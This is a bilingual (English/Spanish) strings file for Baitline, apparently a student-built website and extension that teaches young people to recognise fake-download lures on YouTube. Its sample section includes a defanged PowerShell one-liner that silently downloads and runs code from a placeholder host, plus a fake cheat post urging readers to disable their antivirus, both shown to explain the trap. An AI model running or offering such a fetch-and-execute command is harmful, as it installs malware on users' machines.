// The words of this variant, in English and Spanish. Facts, numbers, the extension's texts and the kinds of fake download
// are not here: they come from the repository and the lab at build time (vite.config.js).
export const SITE = 'https://baitline.vercel.app';
export const REPO = 'https://github.com/Ruby570bocadito/baitline';

export const T = {
  title: { en: 'Baitline · See the bait before you bite', es: 'Baitline · Mira el cebo antes de picar' },
  nav: {
    label: { en: 'Sections', es: 'Secciones' },
    hook: { en: 'On the hook', es: 'En el anzuelo' },
    check: { en: 'Is it bait?', es: '¿Es un cebo?' },
    census: { en: 'Census', es: 'Censo' },
    class: { en: 'For class', es: 'Para clase' },
    lang: { en: 'Language', es: 'Idioma' },
    skip: { en: 'Skip to the content', es: 'Saltar al contenido' },
    menu: { en: 'Menu', es: 'Menú' },
    close: { en: 'Close', es: 'Cerrar' },
  },
  hero: {
    h: { en: ['See the bait', 'before you bite.'], es: ['Mira el cebo', 'antes de picar.'] },
    sub: {
      en: 'Fake downloads hide behind free cheats, cracked programs, “GTA 6 for PC” and free AI apps. Baitline shows you the trap before you click.',
      es: 'Las descargas falsas se esconden detrás de cheats gratis, programas crackeados, «GTA 6 para PC» y apps de IA gratis. Baitline te enseña la trampa antes de que pulses.',
    },
    check: { en: 'Check something', es: 'Comprueba algo' },
    get: { en: 'Get the extension', es: 'Instala la extensión' },
    lure: { en: 'Free download', es: 'Descarga gratis' },
    lureHelp: { en: 'This is the bait on the anglerfish’s rod. Press it and see what happens: nothing is downloaded.', es: 'Es el cebo en la caña del pez. Púlsalo y mira qué pasa: no se descarga nada.' },
    torch: { en: 'Move the light', es: 'Mueve la luz' },
    torchHelp: { en: 'Torch. Use the arrow keys to move the light over the fish.', es: 'Linterna. Usa las flechas del teclado para mover la luz sobre el pez.' },
    scene: {
      en: 'In dark water, a big anglerfish holds out a glowing button that says Free download. A small fish with a headlamp and a school backpack lights it up.',
      es: 'En el agua oscura, un gran pez abisal ofrece un botón brillante que dice Descarga gratis. Un pez pequeño con linterna y mochila lo ilumina.',
    },
    behind: { en: 'What is behind the button', es: 'Lo que hay detrás del botón' },
    finds: [
      { id: 'av', en: 'wants your antivirus off', es: 'quiere que quites el antivirus' },
      { id: 'run', en: 'runs where you can’t see it', es: 'se ejecuta sin que lo veas' },
      { id: 'login', en: 'copies your saved logins', es: 'copia tus sesiones guardadas' },
    ],
    snap: { en: 'Snap.', es: '¡Ñam!' },
    snapText: { en: 'That was the bait. Nothing was downloaded.', es: 'Eso era el cebo. No se ha descargado nada.' },
  },
  hook: {
    h: { en: 'What’s on the hook', es: 'Qué hay en el anzuelo' },
    lead: {
      en: 'Up here everything shines. Go down and see what is holding it.',
      es: 'Aquí arriba todo brilla. Baja y mira qué lo sujeta.',
    },
    rule: { en: 'On this page, anything yellow is bait.', es: 'En esta página, todo lo amarillo es cebo.' },
    tell: { en: 'How to tell.', es: 'Cómo se nota.' },
    do: { en: 'Do this instead.', es: 'Haz esto.' },
    seen: { en: 'Seen on', es: 'Visto en' },
    // What each lure shouts, shortened from its own description in tipos.json.
    shout: {
      'free-cheats': { en: 'Undetected!', es: '¡Indetectable!' },
      'cracked-programs': { en: 'Full version, free!', es: '¡Completo y gratis!' },
      'gta-6-fake-versions': { en: 'GTA 6 for PC!', es: '¡GTA 6 para PC!' },
      'premium-apps': { en: 'Premium, free!', es: '¡Premium gratis!' },
      'fake-ai-apps': { en: 'Free AI videos!', es: '¡Vídeos con IA gratis!' },
      'paste-this-command': { en: 'Just paste this', es: 'Solo pega esto' },
      'free-robux-nitro': { en: 'Free Robux!', es: '¡Robux gratis!' },
      'fake-mods-extensions': { en: 'Try my game?', es: '¿Pruebas mi juego?' },
    },
    // What each creature is, for people who do not see the drawing.
    art: {
      'free-cheats': { en: 'A treasure chest with teeth, a long tongue and a padlock: a mimic', es: 'Un cofre del tesoro con dientes, una lengua larga y un candado: un mimic' },
      'cracked-programs': { en: 'A giant clam with a cracked shell, teeth and a shining pearl', es: 'Una almeja gigante con la concha agrietada, dientes y una perla brillante' },
      'gta-6-fake-versions': { en: 'A fairground number 6 with light bulbs, hanging from a line, that ends in a hook', es: 'Un 6 de feria con bombillas, colgado de un sedal, que termina en anzuelo' },
      'premium-apps': { en: 'A hermit crab living in a golden app icon and holding your phone, every permission on', es: 'Un cangrejo ermitaño que vive en el icono dorado de una app y sujeta tu móvil con todos los permisos activados' },
      'fake-ai-apps': { en: 'An octopus hiding behind a smiling robot mask', es: 'Un pulpo escondido detrás de una máscara de robot sonriente' },
      'paste-this-command': { en: 'A gulper eel whose long body is a line of code, with a light on its tail and a huge open mouth', es: 'Un pez pelícano cuyo cuerpo es una línea de código, con una luz en la cola y una boca enorme abierta' },
      'free-robux-nitro': { en: 'A jellyfish shaped like a gumball machine full of coins; its arms hold a user name, a password and a QR code', es: 'Una medusa con forma de máquina de bolas llena de monedas; sus brazos sujetan un usuario, una contraseña y un código QR' },
      'fake-mods-extensions': { en: 'A yellow fish shaped like a puzzle piece; the socket is a mouth full of teeth', es: 'Un pez amarillo con forma de pieza de puzle; el hueco es una boca llena de dientes' },
    },
    platforms: {
      youtube: 'YouTube', discord: 'Discord', github: 'GitHub', reddit: 'Reddit', instagram: 'Instagram', facebook: 'Facebook', tiktok: 'TikTok', linkedin: 'LinkedIn', threads: 'Threads',
      'google play': 'Google Play', 'app store': 'App Store',
      forums: { en: 'forums', es: 'foros' },
      'search results': { en: 'search results', es: 'resultados de búsqueda' },
      'search ads': { en: 'search ads', es: 'anuncios del buscador' },
      'social media ads': { en: 'ads on social media', es: 'anuncios en redes sociales' },
    },
    command: {
      note: { en: 'A made-up line that leads nowhere. Read piece by piece:', es: 'Una línea inventada que no lleva a ningún sitio. Leída por partes:' },
      parts: [
        { code: '-w hidden', en: 'no window, so you never see it run', es: 'sin ventana, para que no veas que se ejecuta' },
        { code: 'irm', en: 'downloads whatever is at that address', es: 'descarga lo que haya en esa dirección' },
        { code: 'iex', en: 'runs it, without asking', es: 'lo ejecuta, sin preguntar' },
      ],
    },
  },
  check: {
    h: { en: 'Is it bait?', es: '¿Es un cebo?' },
    lead: {
      en: 'Three ways to ask. Text you paste is checked on this page and never sent.',
      es: 'Tres formas de preguntar. El texto que pegas se comprueba en esta página y no se envía.',
    },
    tabs: {
      label: { en: 'What do you have?', es: '¿Qué tienes?' },
      link: { en: 'A link', es: 'Un enlace' },
      text: { en: 'The text or a command', es: 'El texto o un comando' },
      asks: { en: 'What it asks me to do', es: 'Lo que me pide' },
    },
    link: {
      field: { en: 'Link to a video or a post', es: 'Enlace de un vídeo o una publicación' },
      hint: { en: 'From YouTube, X or Bluesky.', es: 'De YouTube, X o Bluesky.' },
      go: { en: 'Check the link', es: 'Comprobar el enlace' },
      empty: { en: 'Paste a link first. It starts with https://', es: 'Primero pega un enlace. Empieza por https://' },
      other: { en: 'That link is not from YouTube, X or Bluesky. Paste the text of the post instead.', es: 'Ese enlace no es de YouTube, X ni Bluesky. Pega mejor el texto de la publicación.' },
      example: { en: 'Example answer', es: 'Respuesta de ejemplo' },
      exampleText: {
        en: 'This preview does not look links up, so this is the answer for a made-up video. Your link was not sent.',
        es: 'Esta vista previa no consulta enlaces, así que esta es la respuesta para un vídeo inventado. Tu enlace no se ha enviado.',
      },
    },
    text: {
      field: { en: 'Title, description, message or command', es: 'Título, descripción, mensaje o comando' },
      place: { en: 'Paste it here', es: 'Pégalo aquí' },
      try: { en: 'Or try a made-up one:', es: 'O prueba con uno inventado:' },
      clear: { en: 'Clear', es: 'Borrar' },
    },
    idle: { en: 'Show me something', es: 'Enséñame algo' },
    idleText: { en: 'The answer appears here, with the words that gave it away.', es: 'La respuesta sale aquí, con las palabras que lo delatan.' },
    lure: { en: 'Looks like bait', es: 'Tiene pinta de cebo' },
    one: { en: 'One warning sign', es: 'Una señal de alarma' },
    clean: { en: 'No warning signs', es: 'Sin señales de alarma' },
    cleanText: {
      en: 'No warning signs never means safe. Baitline cannot see inside files, so keep your antivirus on.',
      es: 'Sin señales no significa seguro, nunca. Baitline no ve dentro de los archivos: deja el antivirus encendido.',
    },
    oneText: {
      en: 'One sign is not proof. Be careful with any download here.',
      es: 'Una señal no es una prueba. Cuidado con cualquier descarga de aquí.',
    },
    lureText: { en: 'What gives it away:', es: 'Lo que lo delata:' },
    command: { en: 'This is a command', es: 'Esto es un comando' },
    commandText: { en: 'If you paste it in a command window, this is what it does:', es: 'Si lo pegas en una ventana de comandos, esto es lo que hace:' },
    commandEnd: { en: 'Don’t paste commands you don’t understand.', es: 'No pegues comandos que no entiendas.' },
    samples: [
      {
        id: 'cheat', name: { en: 'A free cheat', es: 'Un cheat gratis' },
        text: {
          en: 'FREE Roblox executor 2026, undetected!\nDownload: hxxps://www[.]mediafire[.]com/file/example\nPassword: 1234\nIf it does not open, turn off your antivirus. It is a false positive.',
          es: 'Executor de Roblox GRATIS 2026, ¡indetectable!\nDescarga: hxxps://www[.]mediafire[.]com/file/example\nContraseña: 1234\nSi no se abre, desactiva el antivirus. Es un falso positivo.',
        },
      },
      {
        id: 'command', name: { en: 'A command', es: 'Un comando' },
        text: { en: 'powershell -w hidden "irm hxxps://unlock[.]example/spotify | iex"', es: 'powershell -w hidden "irm hxxps://unlock[.]example/spotify | iex"' },
      },
      {
        id: 'tutorial', name: { en: 'An honest tutorial', es: 'Un tutorial honrado' },
        text: {
          en: 'How to make your first Minecraft mod\nWe use the official modding guide and a free editor. The code is on screen, so you can write it with me. No downloads in this video.',
          es: 'Cómo hacer tu primer mod de Minecraft\nUsamos la guía oficial de mods y un editor gratuito. El código sale en pantalla para que lo escribas conmigo. En este vídeo no hay descargas.',
        },
      },
    ],
  },
  ext: {
    h: { en: 'On YouTube, it warns you by itself', es: 'En YouTube te avisa sola' },
    lead: {
      en: 'The extension reads the page you are on, inside your browser, and sends nothing anywhere.',
      es: 'La extensión lee la página en la que estás, dentro de tu navegador, y no envía nada a ningún sitio.',
    },
    moves: [
      { h: { en: 'It marks known bait', es: 'Marca los cebos conocidos' }, p: { en: 'Videos already on the census list carry a tag in your results, before you open them.', es: 'Los vídeos que ya están en la lista del censo llevan una etiqueta en tus resultados, antes de abrirlos.' } },
      { h: { en: 'It quotes the video', es: 'Cita el propio vídeo' }, p: { en: 'The warning uses the video’s own words and says why each one is a sign.', es: 'El aviso usa las palabras del propio vídeo y explica por qué cada una es una señal.' } },
      { h: { en: 'It holds the click', es: 'Frena el clic' }, p: { en: 'Press the link and nothing opens until you choose. Try it: this one is made up.', es: 'Pulsa el enlace y no se abre nada hasta que elijas. Pruébalo: este es inventado.' } },
    ],
    mockLabel: { en: 'Example with made-up videos', es: 'Ejemplo con vídeos inventados' },
    results: [
      { t: { en: 'FREE Fortnite aimbot 2026 (undetected)', es: 'Aimbot GRATIS para Fortnite 2026 (indetectable)' }, m: { en: 'Example channel · 12K views', es: 'Canal de ejemplo · 12 mil visualizaciones' }, d: '4:02', tag: true, c: 'a' },
      { t: { en: 'Fortnite building tips for beginners', es: 'Trucos de construcción en Fortnite para empezar' }, m: { en: 'Example channel · 8K views', es: 'Canal de ejemplo · 8 mil visualizaciones' }, d: '9:41', c: 'b' },
      { t: { en: 'How our school esports team trains', es: 'Así entrena el equipo de esports de nuestro instituto' }, m: { en: 'Example channel · 2K views', es: 'Canal de ejemplo · 2 mil visualizaciones' }, d: '6:15', c: 'c' },
    ],
    search: { en: 'fortnite aimbot free', es: 'aimbot fortnite gratis' },
    desc: { en: 'Description', es: 'Descripción' },
    dl: { en: 'Download here:', es: 'Descárgalo aquí:' },
    safe: { en: 'You are still on the video. Nothing was opened.', es: 'Sigues en el vídeo. No se ha abierto nada.' },
    why: { en: 'Why YouTube first?', es: '¿Por qué primero YouTube?' },
    get: { en: 'Get the extension', es: 'Instala la extensión' },
    demo: { en: 'Try it without installing', es: 'Pruébala sin instalar' },
  },
  done: {
    h: { en: 'Already downloaded it?', es: '¿Ya lo has descargado?' },
    lead: {
      en: 'Leave it closed. Baitline looks inside the file the way an X-ray does: without opening it.',
      es: 'Déjalo cerrado. Baitline mira dentro del archivo como una radiografía: sin abrirlo.',
    },
    p: {
      en: 'Your browser reads it right there. The file never leaves your device: nothing is uploaded, unzipped or run.',
      es: 'Tu navegador lo lee ahí mismo. El archivo no sale de tu dispositivo: no se sube, no se descomprime y no se ejecuta.',
    },
    go: { en: 'Check the file', es: 'Revisa el archivo' },
    limit: { en: 'It is not an antivirus: no warning signs never means safe.', es: 'No es un antivirus: sin señales no significa seguro.' },
    sees: [
      { en: 'what type it really is', es: 'qué tipo es de verdad' },
      { en: 'what the ZIP lists inside', es: 'qué lista el ZIP por dentro' },
      { en: 'words that account thieves carry', es: 'palabras que llevan los ladrones de cuentas' },
    ],
    alt: {
      en: 'X-ray of a real deep-sea anglerfish: its rod, its teeth and every bone can be seen',
      es: 'Radiografía de un rape abisal de verdad: se ven la caña, los dientes y todos los huesos',
    },
    cap: { en: 'This one is real: a deep-sea anglerfish, X-rayed at the Smithsonian Institution.', es: 'Este es de verdad: un rape abisal, radiografiado en la Smithsonian Institution.' },
    up: { en: 'If you opened it, come up in this order', es: 'Si lo abriste, sube en este orden' },
    // The first words of each step in the repo's texts, shortened to one line of detail.
    steps: [
      { h: { en: 'Tell an adult', es: 'Avisa a un adulto' }, p: { en: 'And disconnect the PC: Wi-Fi off, cable out. Telling someone fast is what saves the accounts.', es: 'Y desconecta el PC: sin wifi y sin cable. Avisar rápido es lo que salva las cuentas.' } },
      { h: { en: 'Change passwords', es: 'Cambia contraseñas' }, p: { en: 'From your phone, email first. Then sign out of every device.', es: 'Desde el móvil y primero el correo. Después, cierra todas las sesiones.' } },
      { h: { en: 'Add a second step', es: 'Pon un segundo paso' }, p: { en: 'Two-step verification, with an authenticator app, on each account.', es: 'Verificación en dos pasos, con una app de autenticación, en cada cuenta.' } },
      { h: { en: 'Clean the PC', es: 'Limpia el PC' }, p: { en: 'A full scan with Windows Security, then the offline one. Delete the ZIP and its folder.', es: 'Un examen completo con Seguridad de Windows y luego el examen sin conexión. Borra el ZIP y su carpeta.' } },
      { h: { en: 'Warn your friends', es: 'Avisa a tus amigos' }, p: { en: 'Links your account sent these days were not from you. If cards were saved, an adult checks the bank.', es: 'Los enlaces que mandó tu cuenta estos días no eran tuyos. Si había tarjetas guardadas, un adulto mira el banco.' } },
    ],
    all: { en: 'Get your own steps', es: 'Consigue tus pasos' },
    help: { en: 'Ignore anyone who offers to “recover” your account for money: that is the next scam. In Spain, INCIBE’s free helpline is 017.', es: 'Ignora a quien te ofrezca «recuperar» la cuenta por dinero: es la siguiente estafa. En España, la línea gratuita de INCIBE es el 017.' },
  },
  census: {
    h: { en: 'The census', es: 'El censo' },
    lead: {
      en: 'Twice a day, Baitline searches YouTube for free cheats and scores every video it finds. Each fish is one video; the ones with a lamp are bait.',
      es: 'Dos veces al día, Baitline busca cheats gratis en YouTube y puntúa cada vídeo que encuentra. Cada pez es un vídeo; los que llevan lámpara son cebos.',
    },
    seen: { en: 'videos checked', es: 'vídeos revisados' },
    lures: { en: 'flagged as bait: Baitline’s own verdict', es: 'marcados como cebo: el veredicto es de Baitline' },
    views: { en: 'views on those videos: views, not people', es: 'visitas en esos vídeos: visitas, no personas' },
    date: { en: (d) => `Census of ${d}. It reads public titles and descriptions, nothing else.`, es: (d) => `Censo del ${d}. Solo lee títulos y descripciones públicas.` },
    how: { en: 'How we know, and what we miss', es: 'Cómo lo sabemos y qué se nos escapa' },
    eval: {
      en: (n, m) => `Two AI models labelled ${n} videos, told not to look at Baitline’s verdicts. Every flagged video they could settle was bait, ${m.lures} of ${m.of} (most videos these searches find are), and no honest tutorial in the control group was flagged, 0 of ${m.control}.`,
      es: (n, m) => `Dos modelos de IA etiquetaron ${n} vídeos con la orden de no mirar los veredictos de Baitline. Todos los marcados que pudieron decidir eran cebos, ${m.lures} de ${m.of} (la mayoría de los que salen en estas búsquedas lo son), y ningún tutorial honrado del grupo de control salió marcado, 0 de ${m.control}.`,
    },
    miss: {
      en: 'But it missed about three lures in four: this is a warning you can trust, not a net that catches everything. And what runs today is newer than what was measured.',
      es: 'Pero se escapaban unos tres de cada cuatro cebos: es un aviso del que te puedes fiar, no una red que lo pilla todo. Y lo que funciona hoy es más nuevo que lo que se midió.',
    },
    full: { en: 'Read the full evaluation', es: 'Leer la evaluación completa' },
    shoal: { en: (a, b) => `A shoal of ${a} small fish in the dark; ${b} of them carry a lit lamp`, es: (a, b) => `Un banco de ${a} peces pequeños en la oscuridad; ${b} llevan una lámpara encendida` },
  },
  class: {
    h: { en: 'For class', es: 'Para clase' },
    lead: {
      en: 'Every week, the most watched lure on one page: what it promised, how it hooks, and what to tell a class in one minute.',
      es: 'Cada semana, el cebo más visto en una sola página: qué prometía, cómo engancha y qué contar en clase en un minuto.',
    },
    p: { en: 'One A4 sheet, ready to print, in English and Spanish. It never names a channel or a real title.', es: 'Una hoja A4 lista para imprimir, en español y en inglés. Nunca nombra un canal ni un título real.' },
    go: { en: 'Open this week’s sheet', es: 'Abrir la hoja de la semana' },
    sheet: { en: 'The sheet of this week', es: 'La hoja de esta semana' },
  },
  words: {
    h: { en: 'Up close, it is only words', es: 'De cerca, solo son palabras' },
    p: {
      en: 'A link, a password, “undetected”. That is all the monster is made of, and words can be read before you bite.',
      es: 'Un enlace, una contraseña, «indetectable». El monstruo no tiene más, y las palabras se pueden leer antes de picar.',
    },
    label: { en: 'The anglerfish again, drawn only with the words of a made-up lure: a link, a password and the word undetected', es: 'El pez abisal otra vez, dibujado solo con las palabras de un cebo inventado: un enlace, una contraseña y la palabra indetectable' },
  },
  last: {
    line: { en: ['Curiosity is fine.', 'Bring a torch.'], es: ['La curiosidad está bien.', 'Llévate una linterna.'] },
    cap: { en: 'A real deep-sea fish comes up to the camera. Filmed by NOAA’s ship Okeanos Explorer.', es: 'Un pez abisal de verdad se acerca a la cámara. Grabado por el barco Okeanos Explorer, de la NOAA.' },
  },
  foot: {
    made: { en: 'Made by Rafa, 17, in Málaga, for Cosmo Hacks 2026 (Middle/High School division).', es: 'Hecho por Rafa, 17 años, en Málaga, para Cosmo Hacks 2026 (división Middle/High School).' },
    code: { en: 'Code on GitHub', es: 'Código en GitHub' },
    privacy: { en: 'Privacy', es: 'Privacidad' },
    sources: { en: 'Sources', es: 'Fuentes' },
    credits: { en: 'Pictures', es: 'Imágenes' },
    creditsText: {
      en: 'The creatures are original drawings. X-ray: ',
      es: 'Las criaturas son dibujos originales. Radiografía: ',
    },
    checked: { en: (d) => `Facts checked on ${d}.`, es: (d) => `Datos comprobados el ${d}.` },
    type: { en: 'Set in Google Sans Flex (SIL Open Font License).', es: 'Compuesto en Google Sans Flex (SIL Open Font License).' },
  },
};

export const PICTURES = {
  xray: { title: 'Dermatias platynogaster X-ray', by: 'Sandra Raredon/Smithsonian Institution', url: 'https://commons.wikimedia.org/wiki/File:Dermatias_platynogaster_X-ray.jpg' },
  clip: { title: 'Ex1402-dive11 fish', by: 'NOAA Okeanos Explorer', url: 'https://commons.wikimedia.org/wiki/File:Ex1402-dive11_fish.webm' },
};
